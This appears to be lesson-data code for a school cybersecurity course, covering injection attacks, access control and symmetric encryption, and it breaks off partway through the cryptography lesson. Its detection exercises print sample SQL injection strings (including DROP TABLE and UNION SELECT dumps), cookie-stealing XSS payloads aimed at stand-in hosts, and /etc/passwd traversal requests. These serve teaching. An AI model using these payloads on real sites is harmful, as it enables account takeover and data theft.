// AP Cybersecurity Classroom Edition · Unit 5: Securing Applications and Data. All writing is original CyberTeaches content.
// Format: see lessons/u1.js. Code with angle brackets goes in scenes or spot lines (escaped), never in q / a text.
(function(CY){
CY.lesson({
  id: '5.1', title: 'Application and Data Attacks', tagline: 'SQL injection, XSS, broken access control and data breaches',
  goal: 'Explain how attacks like SQL injection and cross-site scripting abuse untrusted input, and recognize them in input fields and logs.',
  learn: [
    { h: 'Never trust user input', html: `<p>Apps take input from people: search boxes, login forms, comments, web addresses. Many attacks work by typing <b>code</b> where the app expected <b>data</b>. If the app does not check its input, it may run the attacker's code.</p>` },
    { h: 'SQL injection', html: `<p>Many apps store data in a database and talk to it with <b>SQL</b>. If the app glues user input straight into a SQL command, an attacker can add their own commands.</p>
      <p>For example, typing <code>' OR 1=1 --</code> into a login box can turn the check "is the password right?" into "is 1 equal to 1?", which is always true. Attackers use SQL injection to log in without a password, read whole tables of data, or delete them.</p>`,
      scene: { log: ['Normal:   SELECT * FROM users WHERE name = \'maya\' AND pw = \'********\'', 'Attack:   SELECT * FROM users WHERE name = \'\' OR 1=1 --\' AND pw = \'\'', '          (everything after -- is ignored, and 1=1 is always true)'] } },
    { h: 'Cross-site scripting (XSS)', html: `<p><b>XSS</b> puts a <b>script</b> into a web page so it runs in <b>other users' browsers</b>. For example, an attacker posts a comment containing <code>&lt;script&gt;...&lt;/script&gt;</code>. Everyone who views the comment runs that script, which can steal their session cookie and take over their account.</p>`,
      tip: 'SQL injection attacks the database (server side). XSS attacks other users\' browsers (client side).' },
    { h: 'Other app and data weaknesses', html: `<ul><li><b>Broken access control:</b> changing <code>?student=1042</code> to <code>?student=1043</code> in the address bar shows another student's grades.</li><li><b>Directory traversal:</b> using <code>../</code> in a file path to reach files outside the allowed folder.</li><li><b>Outdated libraries:</b> apps built on old code with known holes.</li><li><b>Misconfiguration:</b> a cloud storage folder left public, or error messages that reveal secrets.</li><li><b>Data breach:</b> sensitive data is accessed or stolen by someone without permission.</li></ul>` }
  ],
  vocab: [['input', 'data a person types or sends into an app', 'entrada'], ['SQL injection', 'typing database commands into an input box', 'inyección SQL'],
    ['database', 'an organized place where an app stores data', 'base de datos'], ['cross-site scripting (XSS)', 'putting a script into a page so it runs for other users', 'secuencia de comandos en sitios cruzados'],
    ['access control', 'rules about who can see or change data', 'control de acceso'], ['data breach', 'when private data is seen or stolen without permission', 'filtración de datos'],
    ['directory traversal', 'using ../ to reach files outside the allowed folder', 'recorrido de directorios']],
  frames: ['This input is an attack because ___.', 'The app trusted ___ when it should have ___.', 'This attack harms ___ (confidentiality, integrity or availability).'],
  recap: 'Untrusted input is the root of many attacks. SQL injection targets the database, XSS targets other users\' browsers, and broken access control lets users see data that is not theirs.',
  challenges: [
    { t: 'mc', q: 'What do SQL injection and cross-site scripting have in common?', a: ['Both put code into input the app trusted', 'Both need physical access to a server', 'Both are types of Wi-Fi attacks', 'Both only work on phones'], c: 0,
      why: 'Both are injection attacks: the attacker types code where the app expected plain data.' },
    { t: 'spot', title: 'Login form attempts', mono: true, q: 'Tap each username someone typed that is a SQL injection attempt.',
      lines: ['maya.rivera', '\' OR 1=1 --', 'jlee2027', 'admin\' --', 'sam_ortiz', '\'; DROP TABLE students; --'],
      c: [1, 3, 5], hint: 'Look for quote marks, SQL words and the -- comment sign.',
      why: 'Quotes, OR 1=1, DROP TABLE and -- are SQL tricks to change the command. The others are normal usernames.' },
    { t: 'spot', title: 'Comment box', mono: true, q: 'Tap each comment that is a cross-site scripting attempt.',
      lines: ['Great game last night!', '<script>fetch("//evil.site/?c="+document.cookie)</script>', 'Can we get the homework link?', '<img src=x onerror="alert(document.cookie)">', 'See you at practice :)'],
      c: [1, 3], hint: 'Look for HTML tags that run JavaScript.',
      why: 'A script tag and an image with an onerror script both try to run code in other readers\' browsers.' },
    { t: 'sort', q: 'Which attack is each one?', bins: ['SQL injection', 'XSS', 'Broken access control'],
      items: [['Typing a database command into the search box to dump the user table', 0], ['Posting a comment with a script that steals viewers\' cookies', 1], ['Changing the student number in the web address to see someone else\'s grades', 2], ['Logging in with a username that makes the password check always true', 0], ['A forum profile with code that runs when others view it', 1], ['A regular user opening the admin page just by typing its address', 2]],
      why: 'Database commands = SQL injection. Scripts running for other users = XSS. Seeing or doing things you should not be allowed to = broken access control.' },
    { t: 'mc', q: 'A student changes the address bar from report.php?id=1042 to report.php?id=1043 and sees another student\'s report card. What is the weakness?', a: ['Broken access control', 'A weak Wi-Fi password', 'A DDoS attack', 'Phishing'], c: 0,
      why: 'The app never checked whether this user may see record 1043. That is broken access control.' },
    { t: 'mc', q: 'XSS attacks mainly run their code in…', a: ['Other users\' web browsers', 'The database server', 'The Wi-Fi router', 'The printer'], c: 0,
      why: 'The injected script is sent to and runs in every visitor\'s browser.' },
    { t: 'type', q: 'Typing database commands into an input box to trick an app is called SQL ___. Type the missing word.', ans: ['injection'], ph: 'one word',
      hint: 'The attacker "injects" code.', why: 'SQL injection inserts SQL commands into input the app trusted.' },
    { t: 'spot', title: 'Web server log', mono: true, q: 'Tap each request that is a directory traversal attempt.',
      lines: ['GET /files?name=lab3_worksheet.pdf', 'GET /files?name=../../../etc/passwd', 'GET /files?name=syllabus.docx', 'GET /files?name=..%2F..%2Fconfig%2Fdb_password.txt', 'GET /images/logo.png'],
      c: [1, 3], hint: 'Look for ../ (sometimes written as ..%2F) climbing out of the folder.',
      why: '../ climbs up out of the allowed folder to reach system and secret files. %2F is just an encoded slash.' },
    { t: 'multi', q: 'Which situations are data breaches? Choose all that apply.', a: ['An attacker downloads 50,000 student records', 'A cloud folder of medical files is left public and strangers open it', 'A worker emails a spreadsheet of SSNs to the wrong person outside the company', 'A website is slow for one hour', 'A student forgets their password'],
      c: [0, 1, 2], why: 'A breach is sensitive data seen or taken without permission, whether by an attack or a mistake.' },
    { t: 'sort', q: 'Which part of the CIA triad does each attack mainly harm?', bins: ['Confidentiality', 'Integrity', 'Availability'],
      items: [['SQL injection that reads every password hash', 0], ['SQL injection that changes grades', 1], ['SQL injection that deletes the students table', 2], ['XSS that steals login cookies', 0]],
      why: 'Reading data = confidentiality, changing it = integrity, deleting it so nobody can use it = availability.' },
    { t: 'order', q: 'Put this SQL injection attack in order.', items: ['The attacker finds a login form', 'They type \' OR 1=1 -- as the username', 'The app adds the input straight into its SQL command', 'The database treats the check as always true', 'The attacker is logged in without a password'],
      why: 'The attack works only because the app put untrusted input straight into the command.' },
    { t: 'mc', q: 'AP-style: What is the root cause of most injection attacks?', a: ['The app trusts user input without checking it', 'The server is too slow', 'Users choose long passwords', 'The website uses HTTPS'], c: 0,
      why: 'Injection happens when input is treated as code. The fix is to check input and keep it separate from commands (next lessons).' }
  ],
  teacher: {
    overview: 'Students learn that many application attacks come from trusting user input. They recognize SQL injection, cross-site scripting, broken access control and directory traversal in inputs, URLs and logs, and connect each attack to the CIA triad and to data breaches.',
    objectives: ['Explain why apps must not trust user input.', 'Recognize SQL injection and XSS attempts in inputs and logs.', 'Identify broken access control and directory traversal.', 'Define a data breach and connect app attacks to the CIA triad.'],
    skills: [['Detect attacks', 'spot injection attempts in inputs and logs'], ['Analyze risk', 'explain what each attack harms'], ['Mitigate risk', 'name the weakness behind each attack']],
    csta: ['3A-NI-05', '3B-NI-04', '3A-NI-06'], cte: ['A5.2', 'A5.3', '8.8'],
    wida: ['explain cause and effect: what happens when an app trusts input', 'compare two attacks using both and but', 'describe evidence from a log using because'],
    warmup: { title: 'Fill in the blank', scene: { paper: 'A sign says: "Write your name: ________ and you will be let in."\nOne person writes: "Maya".\nAnother writes: "Maya. Also, let everyone in for free."' },
      prompt: 'What would happen if the guard followed the card exactly?', reveal: 'The guard trusted the input. Apps do the same thing in SQL injection: the attacker adds commands where the app expected only a name.' },
    teach: [
      { kicker: 'Big idea', title: 'Never trust input', cards: [['Input', 'Forms, search boxes, URLs, comments'], ['Data vs. code', 'Attackers type code where data was expected'], ['Result', 'The app runs the attacker\'s commands']], note: 'This is the root cause for the whole lesson.' },
      { kicker: 'Detect attacks', title: 'SQL injection vs. XSS', cards: [['SQL injection', 'Targets the database: \' OR 1=1 --'], ['XSS', 'Targets other users\' browsers: <script>'], ['Clues', 'Quotes, --, DROP TABLE, script tags']], note: 'Only test these on practice sites built for it (a cyber range), never on real sites.' },
      { kicker: 'Analyze risk', title: 'Other weaknesses', cards: [['Broken access control', 'Change id=1042 to 1043'], ['Directory traversal', '../../etc/passwd'], ['Old libraries', 'Known holes'], ['Data breach', 'Data seen or taken without permission']], note: 'Broken access control is the most common web app weakness.' }
    ],
    guided: { title: 'Name the attack', items: [["Username typed: ' OR 1=1 --", 'SQL injection'], ['Comment contains a <script> tag', 'XSS'], ['URL changed from id=5 to id=6 shows another user', 'Broken access control'], ['File name ../../config.txt', 'Directory traversal']] },
    misconceptions: ['"HTTPS stops SQL injection." HTTPS encrypts traffic; it does not check what the input says.', '"XSS attacks the server." XSS runs in other users\' browsers.', '"Hiding a link keeps a page private." If the app does not check access, anyone who types the address gets in.'],
    career: 'Application security engineers and web penetration testers look for injection and access control flaws before attackers do. Bug bounty hunters get paid for reporting them.',
    exit: { scene: { log: ['GET /search?q=history+notes', "GET /search?q=' UNION SELECT username,password FROM users --", 'GET /profile?id=2211 (logged in as user 2210)'] }, qs: ['Which two lines are attacks? Name each one.', 'What weakness did each attack use?'], a: 'Line 2: SQL injection; line 3: broken access control (viewing another user) · the app trusted input in the query, and it did not check whether user 2210 may see profile 2211.' },
    classwork: {
      A: { title: 'Name that attack', skill: 'Detect attacks', instr: 'Write the attack name and the part of the CIA triad it mainly harms.', cols: ['What happened', 'Attack', 'C, I or A?'],
        rows: [["A login username of ' OR 1=1 -- logs the attacker in", 'SQL injection', 'Confidentiality'], ['A forum comment with a script steals readers\' cookies', 'XSS', 'Confidentiality'], ['Changing id=88 to id=89 shows another patient\'s record', 'Broken access control', 'Confidentiality'], ["A search box input of '; DROP TABLE orders; -- deletes data", 'SQL injection', 'Availability / integrity'], ['A file request for ../../config/passwords.txt works', 'Directory traversal', 'Confidentiality']] },
      B: { title: 'Read the web log', skill: 'Detect attacks · Analyze evidence', scene: { log: ['TIME   USER   REQUEST', '09:01  u2040  GET /grades?student=2040', '09:02  u2040  GET /grades?student=2041', '09:02  u2040  GET /grades?student=2042', '09:10  guest  POST /login  user=admin\'--', '09:15  u3001  POST /comment  text=<script>new Image().src="//x.io/?"+document.cookie</script>', '09:20  u1777  GET /files?f=../../../etc/passwd'] },
        qs: [['Name each attack you see and the line(s) that show it.', 4, 'u2040 at 09:02: broken access control (viewing other students\' grades); 09:10: SQL injection (admin\'--); 09:15: XSS (script stealing cookies); 09:20: directory traversal (../../../etc/passwd).'], ['Which attack could affect every student who visits the page? Why?', 2, 'The XSS comment: its script runs in the browser of everyone who views the comment.']] },
      C: { title: 'What went wrong?', skill: 'Analyze risk', instr: 'Write the weakness that allowed each attack.',
        items: [['SQL injection on the login form', 'The app put user input straight into its SQL command without checking or separating it.'], ['XSS in the comments', 'The site showed comments as code instead of plain text.'], ['Seeing another student\'s grades by changing the URL', 'The app did not check whether the logged-in user owned that record.']] },
      D: [
        { q: 'Which attack runs code in other users\' browsers?', a: ['Cross-site scripting', 'SQL injection', 'DDoS', 'Port scan'], c: 0 },
        { q: "The input ' OR 1=1 -- is a sign of…", a: ['SQL injection', 'Phishing', 'Tailgating', 'Brute force'], c: 0 },
        { q: 'Changing id=10 to id=11 in a URL and seeing someone else\'s data is…', a: ['Broken access control', 'Encryption', 'Hashing', 'A firewall'], c: 0 },
        { q: 'What is the root cause of most injection attacks?', a: ['Trusting user input', 'Slow servers', 'Long passwords', 'Too many backups'], c: 0 }
      ],
      reflect: ['Why should developers treat every input as possibly dangerous?', 'Attackers control what they type. If the app trusts input, the attacker can turn it into commands or scripts.'],
      E: { pics: [['⌨️ What a user types into an app is called…', ['input', 'output', 'Wi-Fi'], 0], ['🗄️ An app stores data in a…', ['database', 'backpack', 'cable'], 0]],
        bank: ['input', 'script', 'database', 'check'], frames: [['Apps should ___ every input.', 'check'], ['XSS puts a ___ in a web page.', 'script'], ['SQL injection attacks the ___.', 'database'], ['Never trust user ___.', 'input']] }
    }
  }
});

CY.lesson({
  id: '5.2', title: 'Access Controls', tagline: 'Data classification, authorization, RBAC, least privilege and separation of duties',
  goal: 'Classify data by sensitivity and design access controls using roles, least privilege and separation of duties.',
  learn: [
    { h: 'Authentication vs. authorization', html: `<ul><li><b>Authentication:</b> proving who you are (Unit 4).</li><li><b>Authorization:</b> deciding what you are allowed to do once you are in.</li></ul><p>A student and a teacher can both log in to the gradebook (authentication), but only the teacher may change grades (authorization).</p>`,
      tip: 'AuthN = who are you? AuthZ = what may you do?' },
    { h: 'Classify the data first', html: `<p><b>Data classification</b> labels data by how much harm it would cause if leaked. A school might use:</p>`,
      scene: { table: [['Label', 'Examples', 'Who may see it'], ['Public', 'Lunch menu, sports schedule', 'Anyone'], ['Internal', 'Staff meeting notes, lesson plans', 'Staff'], ['Confidential', 'Grades, attendance, home addresses', 'Only people who need it'], ['Restricted', 'Health records, SSNs, special education files', 'A very small group, with logging']] },
      tip: 'The more sensitive the label, the stronger the controls: encryption, MFA, logging and fewer people.' },
    { h: 'Access control models and principles', html: `<ul><li><b>Role-based access control (RBAC):</b> permissions go to roles (student, teacher, counselor, admin), and people get roles. Easy to manage for thousands of users.</li><li><b>Least privilege:</b> give only the access needed for the job, nothing extra.</li><li><b>Need to know:</b> even with a high role, see only the data your task needs.</li><li><b>Separation of duties:</b> split important tasks so no one person can do them alone (one person requests a payment, another approves it).</li><li><b>Access reviews:</b> check regularly and remove access people no longer need.</li></ul>` },
    { h: 'Managerial controls for data', html: `<ul><li><b>Data handling policy:</b> how each label may be stored, shared and destroyed.</li><li><b>Privacy laws:</b> in the US, FERPA protects student education records and HIPAA protects health records.</li><li><b>Data retention:</b> keep data only as long as needed, then destroy it safely.</li></ul>` }
  ],
  vocab: [['authorization', 'deciding what a user is allowed to do', 'autorización'], ['data classification', 'labeling data by how sensitive it is', 'clasificación de datos'],
    ['role-based access control', 'giving permissions to roles instead of to each person', 'control de acceso basado en roles'], ['least privilege', 'only the access needed for the job', 'mínimo privilegio'],
    ['separation of duties', 'splitting a task so one person cannot do it alone', 'separación de funciones'], ['permission', 'what an account is allowed to do', 'permiso'],
    ['confidential', 'private data only certain people may see', 'confidencial']],
  frames: ['This data is ___ because ___.', 'The ___ role should be able to ___ but not ___.', 'Separation of duties stops ___.'],
  recap: 'Authentication = who you are; authorization = what you may do. Classify data, give permissions to roles, follow least privilege, split critical duties and review access often.',
  challenges: [
    { t: 'mc', q: 'A student logs in to the gradebook but cannot change any grades. Which control is stopping them?', a: ['Authorization', 'Authentication', 'Encryption', 'A firewall'], c: 0,
      why: 'The student was authenticated (logged in) but is not authorized to edit grades.' },
    { t: 'sort', q: 'Classify each piece of school data.', bins: ['Public', 'Internal', 'Confidential'],
      items: [['The basketball schedule', 0], ['A student\'s report card', 2], ['Staff meeting notes', 1], ['The lunch menu', 0], ['Students\' home addresses', 2], ['The teacher duty schedule', 1]],
      why: 'Public = safe for anyone. Internal = staff only. Confidential = harm if leaked, so only those who need it.' },
    { t: 'mc', q: 'A district gives permissions to "Teacher", "Counselor" and "Student" roles, then assigns each person a role. What model is this?', a: ['Role-based access control (RBAC)', 'Separation of duties', 'Defense in depth', 'Data retention'], c: 0,
      why: 'RBAC ties permissions to roles, so thousands of people can be managed easily.' },
    { t: 'sort', q: 'With least privilege, should this role have this access?', bins: ['Yes', 'No'],
      items: [['Teacher: edit grades for their own classes', 0], ['Teacher: edit grades for every class in the school', 1], ['Student: view their own grades', 0], ['Student: view the whole class roster with addresses', 1], ['Nurse: view health records', 0], ['Cafeteria worker: view health records (except allergies)', 1]],
      why: 'Least privilege gives exactly what the job needs. (Cafeteria staff may need allergy information, but not full health records.)' },
    { t: 'mc', q: 'At a company, one employee can both create a new vendor and approve payments to it. What is missing?', a: ['Separation of duties', 'Encryption', 'A guest network', 'Antivirus'], c: 0,
      why: 'If one person can create and pay a vendor, they could pay a fake vendor. Splitting the tasks stops this.' },
    { t: 'spot', title: 'Access review', q: 'Tap each account that should have its access removed or reduced.',
      lines: ['Ms. Ortiz (math teacher): edit grades for her 5 classes', 'Mr. Chen (left the district in June): full gradebook access', 'Jordan (student aide last year): still in the "Office Staff" role', 'Dr. Hill (school nurse): health records', 'Coach Ray: edit grades for every class in the school', 'Ms. Patel (counselor): view grades and attendance for her students'],
      c: [1, 2, 4], hint: 'Look for people who left, changed jobs or have more than their job needs.',
      why: 'Mr. Chen left, Jordan\'s job ended, and Coach Ray has far more access than he needs. The others match their jobs.' },
    { t: 'type', q: 'Giving users only the access they need to do their job is the principle of least ___. Type the missing word.', ans: ['privilege'], ph: 'one word',
      hint: 'Privilege means a special right or permission.', why: 'Least privilege limits the damage from a mistake or a stolen account.' },
    { t: 'mc', q: 'Which US law protects students\' education records?', a: ['FERPA', 'HIPAA', 'WPA3', 'HTTPS'], c: 0,
      why: 'FERPA protects education records. HIPAA protects health records.' },
    { t: 'multi', q: 'An attacker steals a student\'s password. Which controls limit the damage? Choose all that apply.', a: ['Least privilege (the student cannot edit grades)', 'RBAC with a limited student role', 'Restricted data visible only to a few staff', 'Giving every account admin rights', 'Sharing one account for the whole class'],
      c: [0, 1, 2], why: 'Good authorization means a stolen low-level account can only reach a little data.' },
    { t: 'order', q: 'Put these data labels in order from least sensitive to most sensitive.', items: ['Public', 'Internal', 'Confidential', 'Restricted'],
      why: 'Each level up causes more harm if leaked, so it gets stronger controls.' },
    { t: 'mc', q: 'A counselor can see grades for all 2,000 students, but she only works with 300 of them. Which principle says she should only see those 300?', a: ['Need to know', 'Defense in depth', 'Availability', 'Hashing'], c: 0,
      why: 'Need to know limits access to the data a person\'s task actually requires.' },
    { t: 'mc', q: 'AP-style: Which control best prevents one employee from secretly sending money to a fake company?', a: ['Require one person to request a payment and a different person to approve it', 'Encrypt the payment database', 'Install antivirus on the accounting computer', 'Use a longer Wi-Fi password'], c: 0,
      why: 'Separation of duties means fraud would need two people working together.' }
  ],
  teacher: {
    overview: 'Students separate authentication from authorization, classify school data by sensitivity, and design access with RBAC, least privilege, need to know, separation of duties and regular access reviews. They meet data privacy laws like FERPA and HIPAA as managerial controls.',
    objectives: ['Distinguish authentication from authorization.', 'Classify data as public, internal, confidential or restricted.', 'Apply RBAC, least privilege and need to know to roles.', 'Explain separation of duties and access reviews.'],
    skills: [['Mitigate risk', 'design roles and permissions'], ['Analyze risk', 'find accounts with too much access'], ['Detect attacks', 'see how stolen accounts are limited by good access control']],
    csta: ['3A-NI-06', '3A-NI-07', '3A-IC-24'], cte: ['A5.3', '8.8', '2.6'],
    wida: ['classify data and justify with because', 'state rules with should, may and may not', 'explain a recommendation to a partner'],
    warmup: { title: 'Keys at school', scene: { paper: 'The custodian has keys to every room.\nA teacher has keys to their own classroom.\nA student has a locker key.' },
      prompt: 'Why does each person get different keys? What if every student had the custodian\'s keys?', reveal: 'Each person gets only what their job needs: least privilege. Apps do the same with roles and permissions.' },
    teach: [
      { kicker: 'Big idea', title: 'AuthN vs. AuthZ', cards: [['Authentication', 'Who are you? (login)'], ['Authorization', 'What may you do? (permissions)']], note: 'Example: both student and teacher log in; only the teacher edits grades.' },
      { kicker: 'Analyze risk', title: 'Data classification', cards: [['Public', 'Lunch menu'], ['Internal', 'Staff notes'], ['Confidential', 'Grades, addresses'], ['Restricted', 'Health records, SSNs']], note: 'Have students suggest more examples for each label.' },
      { kicker: 'Mitigate risk', title: 'Access principles', cards: [['RBAC', 'Permissions by role'], ['Least privilege', 'Only what the job needs'], ['Separation of duties', 'Two people for big tasks'], ['Access reviews', 'Remove old access']], note: 'Laws: FERPA (education records), HIPAA (health records).' }
    ],
    guided: { title: 'Which principle?', items: [['A teacher can only edit their own classes\' grades', 'Least privilege'], ['One person requests a payment, another approves it', 'Separation of duties'], ['Permissions are given to "Counselor" instead of to each counselor', 'RBAC'], ['A former employee\'s access is removed at the yearly check', 'Access review']] },
    misconceptions: ['"If you can log in, you can see everything." Logging in (authentication) is different from permissions (authorization).', '"Admins should have access to everything forever." Even admins need least privilege and regular reviews.', '"Classification is only for the military." Schools and companies label data to choose controls.'],
    career: 'IAM analysts design roles and run access reviews. Privacy officers make sure student and health data follow laws like FERPA and HIPAA.',
    exit: { scene: { paper: 'At a clinic, the front desk worker can view, edit and delete full medical records, and also approve refunds he requests himself.' }, qs: ['Name two access control problems.', 'Fix each one.'], a: 'Too much access (least privilege), and he requests and approves his own refunds (separation of duties) · limit him to scheduling/contact info; require a manager to approve refunds.' },
    classwork: {
      A: { title: 'Label the data', skill: 'Analyze risk', instr: 'Write the label (public, internal, confidential or restricted) and who should see it.', cols: ['Data', 'Label', 'Who should see it'],
        rows: [['Football schedule', 'Public', 'Anyone'], ['Lesson plans', 'Internal', 'Staff'], ['Report cards', 'Confidential', 'The student, parents, their teachers, counselor'], ['Student medical records', 'Restricted', 'School nurse and a few staff, with logging'], ['Staff phone list', 'Internal', 'Staff']] },
      B: { title: 'Design the roles', skill: 'Mitigate risk', scene: { table: [['Data / action', 'Student', 'Teacher', 'Counselor', 'IT admin'], ['View own grades', '?', '-', '-', '-'], ['Edit grades (own classes)', '?', '?', '?', '?'], ['View health records', '?', '?', '?', '?'], ['Create user accounts', '?', '?', '?', '?']] },
        qs: [['Fill in Yes or No for each "?" in the table, using least privilege.', 4, 'View own grades: Student yes. Edit grades: Teacher yes; others no. Health records: none of these roles (nurse only), counselor maybe limited. Create accounts: IT admin yes; others no.'], ['Explain one place where separation of duties would help.', 2, 'Example: the IT admin creates accounts but a principal approves new admin accounts; or grade changes after the term need a counselor\'s approval.']] },
      C: { title: 'Access review', skill: 'Analyze risk · Mitigate risk', instr: 'Decide what to do with each account and why.',
        items: [['A teacher who retired last year still has gradebook access.', 'Disable the account; she no longer needs access.'], ['A student aide is in the "Office Staff" role all year.', 'Remove the role when the job ends, or give a smaller aide role.'], ['A coach can edit grades in every class.', 'Limit him to his own classes (least privilege).']] },
      D: [
        { q: 'Deciding what a logged-in user may do is…', a: ['Authorization', 'Authentication', 'Encryption', 'Hashing'], c: 0 },
        { q: 'Report cards should be labeled…', a: ['Confidential', 'Public', 'Internal for all staff', 'Not labeled'], c: 0 },
        { q: 'Splitting a task so one person cannot finish it alone is…', a: ['Separation of duties', 'RBAC', 'Least privilege', 'Data retention'], c: 0 },
        { q: 'Which law protects student education records?', a: ['FERPA', 'HIPAA', 'GDPR only', 'No law'], c: 0 }
      ],
      reflect: ['Why does least privilege help even when an attacker steals a password?', 'The stolen account can only reach what that user was allowed, so the damage is smaller.'],
      E: { pics: [['🔑 A teacher can change ___, a student cannot.', ['grades', 'the weather', 'lunch'], 0], ['🏷️ A label that shows how private data is is a…', ['classification', 'virus', 'router'], 0]],
        bank: ['role', 'private', 'access', 'approve'], frames: [['My ___ is student.', 'role'], ['Grades are ___ data.', 'private'], ['I only get the ___ I need.', 'access'], ['A manager must ___ the payment.', 'approve']] }
    }
  }
});

CY.lesson({
  id: '5.3', title: 'Protecting Data with Cryptography', tagline: 'Plaintext, ciphertext, keys, symmetric encryption and AES',
  goal: 'Explain how symmetric encryption protects stored data, use a simple cipher, and explain why key length and AES matter.',
  learn: [
    { h: 'Encryption basics', html: `<ul><li><b>Plaintext:</b> readable data ("MEET AT NOON").</li><li><b>Ciphertext:</b> scrambled data ("PHHW DW QRRQ").</li><li><b>Cipher:</b> the method (algorithm) used to scramble it.</li><li><b>Key:</b> the secret that controls the scrambling. Without the key, the ciphertext is useless.</li></ul>
      <p><b>Encrypting</b> turns plaintext into ciphertext; <b>decrypting</b> turns it back. Encryption protects <b>confidentiality</b>.</p>` },
    { h: 'A classic cipher: Caesar', html: `<p>The <b>Caesar cipher</b> shifts every letter by the same number. With a key of 3: A→D, B→E, C→F... so CAT becomes FDW.</p>
      <p>It is easy to break: there are only 25 possible keys (try them all = <b>brute force</b>), and common letters like E show up often (<b>frequency analysis</b>).</p>`,
      scene: { table: [['Plain', 'A', 'B', 'C', 'D', 'E', 'H', 'L', 'O', 'S', 'T'], ['Key 3', 'D', 'E', 'F', 'G', 'H', 'K', 'O', 'R', 'V', 'W']] } },
    { h: 'Symmetric encryption today', html: `<p><b>Symmetric</b> encryption uses the <b>same key</b> to encrypt and decrypt. It is fast, so it protects large amounts of data:</p>
      <ul><li><b>Data at rest:</b> full-disk encryption, encrypted databases and backups.</li><li><b>AES</b> (Advanced Encryption Standard) is the modern standard, with 128-bit or 256-bit keys.</li></ul>
      <p>The <b>key space</b> is the number of possible keys. Each extra bit doubles it. A 256-bit key has more possible keys than there are atoms in the observable universe, so brute force is impossible.</p>`,
      tip: 'The hard part of symmetric encryption is sharing the key safely. That problem is solved by asymmetric cryptography (next lesson).' },
    { h: 'Encryption vs. hashing', html: `<ul><li><b>Encryption</b> is two-way: with the key, you get the original back.</li><li><b>Hashing</b> is one-way: you can never get the original back. It is used to check passwords and file integrity.</li></ul>` }
  ],
  vocab: [['plaintext', 'readable data before encryption', 'texto plano'], ['ciphertext', 'scrambled data after encryption', 'texto cifrado'],
    ['key', 'the secret that locks and unlocks encrypted data', 'clave'], ['symmetric encryption', 'one shared key to encrypt and decrypt', 'cifrado simétrico'],
    ['AES', 'the modern standard for symmetric encryption', 'AES (estándar de cifrado avanzado)'], ['key space', 'how many possible keys there are', 'espacio de claves'],
    ['data at rest', 'stored data, like files on a drive', 'datos en reposo']],
  frames: ['The plaintext ___ becomes the ciphertext ___.', 'This is symmetric because ___.', 'A longer key is safer because ___.'],
  recap: 'Plaintext + key + cipher = ciphertext. Symmetric = one shared key, fast, used for data at rest (AES). Longer keys mean a bigger key space. Hashing is one-way; encryption is two-way.',
  challenges: [
    { t: 'type', q: 'Use a Caesar cipher with a key of 3 (A→D, B→E, C→F...) to encrypt the word CAT. Type the ciphertext.', ans: ['FDW', 'fdw'], ph: '3 letters',
      hint: 'C→F, A→D, T→W.', why: 'Each letter shifts 3 places forward: C→F, A→D, T→W.' },
    { t: 'type', q: 'This message was encrypted with a Caesar key of 3: KHOOR. Decrypt it (shift each letter back 3). Type the plaintext.', ans: ['HELLO', 'hello'], ph: '5 letters',
      hint: 'K→H, H→E, O→L...', why: 'Shifting back 3 gives K→H, H→E, O→L, O→L, R→O = HELLO.' },
    { t: 'sort', q: 'Plaintext or ciphertext?', bins: ['Plaintext', 'Ciphertext'],
      items: [['Meet at the library at 3', 0], ['8f3a9c1e77b2d04a', 1], ['PHHW DW QRRQ', 1], ['Your password reset code is 4821', 0]],
      why: 'Plaintext is readable. Ciphertext looks scrambled until it is decrypted with the key.' },
    { t: 'mc', q: 'Why is the Caesar cipher easy to break?', a: ['There are only 25 possible keys to try', 'It uses a 256-bit key', 'It needs two keys', 'It cannot encrypt letters'], c: 0,
      why: 'With so few keys, an attacker can try them all in seconds (brute force).' },
    { t: 'mc', q: 'In symmetric encryption, how many keys are used?', a: ['One shared key to encrypt and decrypt', 'A public key and a private key', 'No key at all', 'A new key for every letter, thrown away'], c: 0,
      why: 'Symmetric means the same key on both sides.' },
    { t: 'mc', q: 'Which is the modern standard symmetric cipher used for disks, files and Wi-Fi?', a: ['AES', 'Caesar', 'SQL', 'DNS'], c: 0,
      why: 'AES is fast, strong and used almost everywhere for symmetric encryption.' },
    { t: 'order', q: 'Put these key sizes in order from easiest to brute force to hardest.', items: ['Caesar cipher (25 keys)', '40-bit key', '128-bit key', '256-bit key'],
      why: 'Every extra bit doubles the number of possible keys, so longer keys are much harder to brute force.' },
    { t: 'sort', q: 'Encryption or hashing?', bins: ['Encryption (two-way)', 'Hashing (one-way)'],
      items: [['Protecting a laptop drive so the owner can read it later', 0], ['Storing passwords so the site can check them but never read them', 1], ['Sending a secret file you want your friend to open', 0], ['Checking that a downloaded file was not changed', 1]],
      why: 'Use encryption when someone needs the original back. Use hashing to check without ever reversing.' },
    { t: 'mc', q: 'A school backs up student records to a cloud drive. Which control best protects the backup if the cloud account is breached?', a: ['Encrypt the backup with AES before uploading', 'Name the file "nothing_important"', 'Upload it twice', 'Use a slower internet connection'], c: 0,
      why: 'Encrypted data at rest stays unreadable without the key, even if attackers download it.' },
    { t: 'multi', q: 'Which are examples of data at rest? Choose all that apply.', a: ['Files saved on a laptop drive', 'A database on a server', 'A backup on an external drive', 'A video call happening right now', 'A web page loading over the internet'],
      c: [0, 1, 2], why: 'Data at rest is stored. Calls and page loads are data in transit.' },
    { t: 'mc', q: 'What is the biggest challenge with symmetric encryption?', a: ['Sharing the secret key safely with the other person', 'It is too slow for large files', 'It cannot be used on phones', 'It only works with short words'], c: 0,
      why: 'Anyone who gets the shared key can decrypt everything. Asymmetric cryptography helps solve key sharing.' },
    { t: 'mc', q: 'AP-style: An attacker steals an AES-256 encrypted drive but not the key. What is most likely?', a: ['The attacker cannot read the data in any practical amount of time', 'The attacker reads it in minutes by trying every key', 'The data is automatically deleted', 'The attacker can read it if they rename the files'], c: 0,
      why: 'A 256-bit key space is far too large to brute force. Protecting the key is what matters.' }
  ],
  teacher: {
    overview: 'Students learn the vocabulary of encryption (plaintext, ciphertext, cipher, key), encrypt and decrypt with a Caesar cipher, explain why it is weak (brute force, frequency analysis), and connect symmetric encryption, AES and key space to protecting data at rest. They contrast encryption with hashing.',
    objectives: ['Define plaintext, ciphertext, cipher and key.', 'Encrypt and decrypt with a Caesar cipher.', 'Explain why small key spaces are easy to brute force.', 'Describe symmetric encryption and AES for data at rest.', 'Contrast encryption and hashing.'],
    skills: [['Mitigate risk', 'choose encryption to protect stored data'], ['Analyze risk', 'judge cipher strength by key space'], ['Detect attacks', 'recognize brute force against weak ciphers']],
